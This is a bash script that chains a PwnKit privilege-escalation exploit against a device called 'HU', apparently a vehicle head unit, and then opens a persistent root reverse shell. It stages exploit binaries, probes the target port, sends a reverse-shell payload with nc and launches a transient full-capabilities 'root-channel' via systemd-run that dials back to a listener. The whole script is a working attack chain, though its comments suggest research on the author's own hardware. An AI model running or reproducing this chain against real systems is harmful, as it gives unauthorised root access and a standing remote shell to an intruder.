#!/bin/bash
# run-channel.sh — ONE :2021 bootstrap: pwnkit root -> pivot-channel (systemd-run a TRANSIENT
# full-caps reverse shell "root-channel" -> Pi:4004) -> hand :4004 to channel-catch.py which catches it.
# Leaves root-channel dialing (the persistent uptime channel). Needs fc_caps.txt from run-fullcaps.sh.
# NO permanent root (transient unit; gone on HU power-off). NO HU writes.
set -u
KIT="$(cd "$(dirname "$0")/.." && pwd)"; . "$KIT/config.sh"
OUT="${FC_OUT:-$HOME/mbtk_artifacts/fc}"; mkdir -p "$OUT"
sudo ss -K dst "$HU" dport = "$GCF_PORT" 2>/dev/null
pkill -9 -f 'escalate[-]driver' 2>/dev/null; pkill -9 -f 'channel[-]catch' 2>/dev/null
sudo fuser -k "${PORT}/tcp" >/dev/null 2>&1; sleep 2
cp -f "$BIN/pwnkit-gconv.so"        /tmp/pwnkit_gconv.so
cp -f "$BIN/pwnkit-launcher"        /tmp/pwnkit_static
cp -f "$PWN/escalate-driver.py"     /tmp/escalate-driver.py
cp -f "$PAYLOADS/reverse-shell.nonl" /tmp/reverse-shell.nonl
rm -f /tmp/pk_proof.txt /tmp/escalate.log /tmp/channel-catch.log
[ -s /tmp/pwnkit_gconv.so ] && [ -s /tmp/pwnkit_static ] || { echo "pwnkit binaries not staged -> build them: bash setup/pwnkit/src/build_pwnkit.sh; abort"; exit 1; }
ok=0; for i in 1 2 3; do timeout 3 bash -c "echo > /dev/tcp/$HU/$GCF_PORT" 2>/dev/null && { echo "2021 OPEN"; ok=1; break; }; sleep 5; done
[ "$ok" = 1 ] || { echo "2021 REFUSED"; exit 1; }
echo "=== fire: pwnkit -> pivot-channel (systemd-run root-channel) ==="
cd /tmp && FC_OUT="$OUT" FC_P1_GO=0 \
  ROOT_FC="$PWN/pivot-channel.sh" FC_PAYLOAD="$PWN/payload-fullcaps.sh" \
  setsid python3 -u /tmp/escalate-driver.py > /tmp/escalate.log 2>&1 < /dev/null & DRV=$!
# poll until the driver is listening (no blind sleep); cap ~10s
for i in $(seq 1 40); do ss -ltn 2>/dev/null | grep -q ":$PORT " && break; sleep 0.25; done
echo "listener up; firing reverse shell on :$GCF_PORT"
timeout 5 nc "$HU" "$GCF_PORT" < /tmp/reverse-shell.nonl >/dev/null 2>&1
sudo ss -K dst "$HU" dport = "$GCF_PORT" 2>/dev/null
# poll log for root-channel-launch marker; break the instant it appears (cap ~90s)
for i in $(seq 1 90); do grep -qE "ROOTCHAN_DONE|\[fc\] done|No callback" /tmp/escalate.log 2>/dev/null && break; sleep 1; done
echo "===== escalate.log (root-channel launch) ====="; cat /tmp/escalate.log 2>/dev/null
wait "$DRV" 2>/dev/null
# poll until :$PORT is actually free before channel-catch binds it (no blind sleep)
for i in $(seq 1 20); do sudo fuser -k "${PORT}/tcp" >/dev/null 2>&1; ss -ltn 2>/dev/null | grep -q ":$PORT " || break; sleep 0.25; done
echo "=== :$PORT free; channel-catch.py catches root-channel ==="
cd /tmp && FC_WAIT=150 FC_OUT="$OUT" python3 -u "$PWN/channel-catch.py" 2>&1 | tee /tmp/channel-catch.log
echo "root-channel left running; connect any time with: nc -l -p $PORT"
